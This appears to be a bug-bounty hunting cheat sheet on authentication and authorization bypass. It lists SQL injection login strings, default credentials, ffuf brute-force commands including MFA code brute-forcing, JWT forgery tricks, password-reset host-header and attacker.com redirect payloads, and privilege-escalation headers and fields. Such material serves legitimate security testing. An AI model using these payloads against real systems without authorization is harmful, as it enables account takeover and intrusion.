# Hunt: Authentication & Authorization Bypass

## Authentication vs Authorization

- **Authentication (AuthN):** "Who are you?" — bypassing login
- **Authorization (AuthZ):** "What can you do?" — doing things you shouldn't

Both are Critical when bypassed. Test both separately.

## Authentication Bypass Techniques

### 1. Response Manipulation
```http
# Login response shows:
{"success": false, "redirect": "/login"}

# Intercept and change to:
{"success": true, "redirect": "/dashboard"}
# Or change HTTP 401 → 200
```

### 2. SQL Injection in Login
```sql
-- Username field
admin'--
admin'/*
' OR 1=1--
' OR 'x'='x
admin'#    (MySQL)

-- Password field (when username is known)
anything' OR '1'='1
```

### 3. Default Credentials
```
admin:admin
admin:password
admin:123456
admin:admin123
root:root
root:toor
test:test
guest:guest
user:user
```

### 4. Username Enumeration → Brute Force
```
# Different error messages reveal valid usernames:
"Invalid password" → username exists
"User not found" → username doesn't exist

# Timing attack:
# Valid username takes longer (bcrypt hash comparison)
# Invalid username returns instantly

# Tools:
ffuf -u https://target.com/login -X POST \
  -d "username=FUZZ&password=wrong" \
  -w usernames.txt -mc 200 -ms "Invalid password"
```

### 5. Password Reset Flaws

**Predictable token:**
```bash
# Request reset for attacker@evil.com at time T1
# Get token: abc123def456
# Request reset for victim@target.com at time T2 (seconds later)
# Guess token based on T2 timestamp or sequential pattern
```

**Token reuse:**
```
Request reset → get token → use token → token still valid?
Request reset for account A → token still valid for account B?
```

**Host header injection:**
```http
POST /reset-password HTTP/1.1
Host: attacker.com

email=victim@target.com
```
Reset link sent to victim contains `https://attacker.com/reset?token=...`

**Parameter pollution:**
```
email=victim@target.com&email=attacker@evil.com
```

### 6. JWT Attacks

**Algorithm confusion (alg:none):**
```bash
# Decode JWT
echo "eyJhbGciOiJIUzI1NiJ9..." | base64 -d

# Modify payload: {"user":"admin","role":"user"} → {"user":"admin","role":"admin"}
# Change header: {"alg":"HS256"} → {"alg":"none"}
# Remove signature
# Result: header.payload. (note trailing dot, no sig)
```

**HS256 → RS256 confusion:**
```python
# If server uses RS256 but accepts HS256,
# sign the JWT with the server's PUBLIC RSA key (treating it as HMAC secret)
import jwt
public_key = open('public.pem').read()
token = jwt.encode({"user":"admin"}, public_key, algorithm="HS256")
```

**Weak secret brute force:**
```bash
hashcat -a 0 -m 16500 jwt_token.txt wordlist.txt
# Or: jwt-cracker -t JWT_TOKEN -w wordlist.txt
```

**kid header injection:**
```json
{"alg":"HS256","kid":"../../dev/null"}
# Sign with empty string as secret
```

### 7. OAuth Flaws

**State parameter missing/ignored:**
```
# State should be CSRF token — test if it's validated:
1. Start OAuth flow, capture state=abc123
2. Use state=INVALID or remove entirely
3. If flow completes → CSRF on OAuth = account takeover
```

**redirect_uri manipulation:**
```
# Original:
?redirect_uri=https://target.com/callback

# Try:
?redirect_uri=https://attacker.com/callback
?redirect_uri=https://target.com.attacker.com/callback
?redirect_uri=https://target.com/callback/../../../attacker.com
?redirect_uri=https://target.com%252F%252F@attacker.com/callback
```

**Token leakage via Referer:**
```
# If redirect goes to:
https://target.com/callback?code=AUTH_CODE
# And page loads external resources
# → Referer header leaks auth code to attacker.com
```

## Authorization Bypass (Privilege Escalation)

### Horizontal (User A → User B)
See IDOR skill for detailed techniques.

### Vertical (User → Admin)

**Force browse to admin paths:**
```
/admin
/admin/users
/administrator
/manage
/dashboard/admin
/api/admin/users
/api/v1/admin
/console
/actuator (Spring Boot)
/phpMyAdmin
```

**Parameter-based role escalation:**
```
# Normal request:
{"action": "update_profile", "data": {...}}

# Try adding:
{"action": "update_profile", "role": "admin", "data": {...}}
{"action": "update_profile", "is_admin": true, "data": {...}}
```

**Cookie/header manipulation:**
```
# Change:
Cookie: role=user → role=admin
Cookie: is_admin=false → is_admin=true

# Add:
X-Admin: true
X-Role: admin
X-Internal: true
X-Original-URL: /admin
X-Rewrite-URL: /admin
```

**Function-level auth bypass:**
```
# Admin endpoint might check JWT for page access
# But the API it calls might not check
GET /admin/users → 403
GET /api/admin/users → 200?

# Try different HTTP methods
POST /admin/users → 403
GET /admin/users → 200?

# Try trailing content type
GET /admin/users.json
GET /admin/users;.css
```

### Mass Assignment

```json
// Normal user update
{"username": "john", "email": "john@test.com"}

// Try adding privileged fields
{"username": "john", "email": "john@test.com", "role": "admin"}
{"username": "john", "email": "john@test.com", "is_admin": true}
{"username": "john", "email": "john@test.com", "account_type": "premium"}
{"username": "john", "email": "john@test.com", "credits": 99999}
```

## MFA Bypass

```
# Skip MFA step by going directly to post-MFA endpoint
1. Login with valid credentials → MFA page
2. Note session cookie at this point
3. Directly request /dashboard with current cookie
4. Does it work without completing MFA?

# Response manipulation
1. Submit wrong OTP
2. Intercept response: {"success": false}
3. Change to: {"success": true}

# Code reuse
1. Use valid OTP
2. Resend same OTP immediately — does it work again?

# Rate limiting bypass
1. After 3 wrong attempts → locked
2. Try with different IP (X-Forwarded-For: 1.2.3.4)
3. Try different session / clear cookies

# Brute force (if no rate limit)
ffuf -u https://target.com/mfa -X POST \
  -d "otp=FUZZ" \
  -w /dev/stdin <<< $(seq -w 0 999999)
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Auth bypass → admin access | Critical |
| JWT alg:none → account takeover | Critical |
| OAuth redirect_uri → account takeover | Critical |
| Password reset host header → ATO | Critical |
| MFA bypass | Critical |
| Horizontal privilege escalation (IDOR) | High |
| Vertical privesc (user → admin) | Critical |
| Username enumeration alone | Low-Medium |
